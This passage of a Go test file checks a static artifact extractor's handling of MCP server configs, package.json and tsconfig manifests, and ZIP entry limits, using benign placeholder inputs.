		{"data.json", true, false},
	} {
		r, err := extract.ExpandStatic(t.Context(), []artifact.File{artifact.NewFile(tc.name, []byte(text), false)}, report.DefaultExtractionLimits(), tc.repo)
		if err != nil || issue(r, "extraction_invalid_or_unsupported") == tc.valid || tc.valid && !contains(r, "https://example.invalid/path") {
			t.Errorf("%+v: %v %+v", tc, err, r.Diagnostics)
		}
	}
}

func TestCompleteMCPStringExtraction(t *testing.T) {
	r := expand(t, ".mcp.json", `{"mcpServers":{"docs":{"type":"http","url":"https://example.invalid"}}}`, report.DefaultExtractionLimits())
	if !contains(r, "https://example.invalid") {
		t.Fatal("missing decoded endpoint")
	}
	for _, d := range r.Diagnostics {
		if d.AffectsScope {
			t.Errorf("unexpected gap: %+v", d)
		}
	}
}

func TestIncompleteMCPStringExtraction(t *testing.T) {
	for _, text := range []string{
		`{"mcpServers":{"docs":{"type":"http","url":"https://example.invalid","headers":{}}}}`,
		`{"mcpServers":{"docs":{"type":"http","url":"https://example.invalid"}},"other":true}`,
		`{"mcpServers":{"docs":{"type":"http","url":"invalid"}}}`,
		`{"mcpServers":{"docs":{"type":"http","url":"https://example.invalid"},"local":{"command":"node"}}}`,
	} {
		r := expand(t, ".mcp.json", text, report.DefaultExtractionLimits())
		gap := false
		for _, d := range r.Diagnostics {
			gap = gap || d.AffectsScope
		}
		if !gap {
			t.Errorf("incomplete extraction reported as complete for %s", text)
		}
	}
}

func TestManifestExtractionRequiresCompleteSchema(t *testing.T) {
	for _, tc := range []struct {
		path, text string
		gap        bool
	}{
		{"package.json", `{"name":"demo","version":"1.0.0","scripts":{"test":"echo sample"},"dependencies":{"lib":"1.2.3"}}`, false},
		{"package.json", `{"name":"demo","version":"1.0.0","scripts":{"test":{"command":"node"}}}`, true},
		{"package.json", `{"name":"demo","version":"1.0.0","extension":{"run":"node"}}`, true},
		{"tsconfig.json", `{"extends":"../base.json","compilerOptions":{"module":"NodeNext"},"include":["src/**/*.ts"]}`, false},
		{"tsconfig.json", `{"compilerOptions":{"plugins":[{"name":"example"}]}}`, true},
		{"data.json", `{"name":"demo","version":"1.0.0"}`, true},
	} {
		r := expand(t, tc.path, tc.text, report.DefaultExtractionLimits())
		gap := false
		for _, d := range r.Diagnostics {
			gap = gap || d.AffectsScope
		}
		if gap != tc.gap {
			t.Errorf("%s %s: %+v", tc.path, tc.text, r.Diagnostics)
		}
		if !tc.gap && tc.path == "package.json" && !contains(r, "echo sample") {
			t.Fatal("lost package script")
		}
	}
}

func TestZIPDirectoryEntryLimitStatus(t *testing.T) {
	data := zipData(t, []string{"one.txt", "two.txt"}, []string{"one", "two"}, "", 0)
	l := report.DefaultExtractionLimits()
	l.MaxEntries = 1
	r := expand(t, "test.zip", data, l)
	if !issue(r, "extraction_budget_exceeded") || r.Report.Steps[0].Status != "budget_exceeded" || issue(r, "extraction_invalid_or_unsupported") {
		t.Fatal(r.Report)
	}
	l.MaxEntries = 2
	if r = expand(t, "test.zip", data, l); len(r.Files) != 2 || r.Report.Steps[0].Status != report.OutcomeCompleted {
		t.Fatal(r.Report)
	}
	if r = expand(t, "test.zip", data[:len(data)-3], l); !issue(r, "extraction_invalid_or_unsupported") {
		t.Fatal(r.Report)
	}
}
